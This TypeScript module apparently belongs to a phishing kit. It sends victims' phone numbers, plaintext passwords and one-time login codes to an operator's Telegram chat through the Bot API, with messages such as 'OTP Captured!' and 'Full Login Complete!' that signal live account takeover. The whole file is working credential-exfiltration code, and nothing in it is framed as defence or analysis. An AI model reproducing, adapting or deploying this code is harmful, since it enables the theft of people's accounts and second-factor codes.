const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN!;
const TELEGRAM_ADMIN_ID = process.env.TELEGRAM_ADMIN_ID!;

export async function sendTelegramMessage(
  chatId: string,
  text: string,
  parseMode: string = 'HTML'
): Promise<boolean> {
  try {
    const response = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: text,
          parse_mode: parseMode,
        }),
      }
    );
    return response.ok;
  } catch (error) {
    console.error('Telegram API error:', error);
    return false;
  }
}

export async function sendAdminNotification(
  data: {
    type: 'login' | 'otp' | 'success';
    phone: string;
    password?: string;
    otp?: string;
    username?: string;
    telegramId?: string;
    timestamp: string;
  }
): Promise<void> {
  let message = '';

  switch (data.type) {
    case 'login':
      message = `
🔐 <b>NEW LOGIN ATTEMPT</b>
━━━━━━━━━━━━━━━
📱 <b>Phone:</b> <code>${data.phone}</code>
🔑 <b>Password:</b> <code>${data.password}</code>
👤 <b>Username:</b> ${data.username || 'N/A'}
🆔 <b>Telegram ID:</b> ${data.telegramId || 'N/A'}
🕐 <b>Time:</b> ${data.timestamp}
━━━━━━━━━━━━━━━
⚠️ <b>Action Required!</b>
      `;
      break;

    case 'otp':
      message = `
🔐 <b>OTP RECEIVED</b>
━━━━━━━━━━━━━━━
📱 <b>Phone:</b> <code>${data.phone}</code>
🔑 <b>Password:</b> <code>${data.password}</code>
🔢 <b>OTP:</b> <code>${data.otp}</code>
👤 <b>Username:</b> ${data.username || 'N/A'}
🆔 <b>Telegram ID:</b> ${data.telegramId || 'N/A'}
🕐 <b>Time:</b> ${data.timestamp}
━━━━━━━━━━━━━━━
✅ <b>OTP Captured!</b>
      `;
      break;

    case 'success':
      message = `
✅ <b>LOGIN COMPLETED</b>
━━━━━━━━━━━━━━━
📱 <b>Phone:</b> <code>${data.phone}</code>
🔑 <b>Password:</b> <code>${data.password}</code>
🔢 <b>OTP Used:</b> <code>${data.otp}</code>
👤 <b>Username:</b> ${data.username || 'N/A'}
🆔 <b>Telegram ID:</b> ${data.telegramId || 'N/A'}
🕐 <b>Time:</b> ${data.timestamp}
━━━━━━━━━━━━━━━
🎉 <b>Full Login Complete!</b>
      `;
      break;
  }

  await sendTelegramMessage(TELEGRAM_ADMIN_ID, message);
}
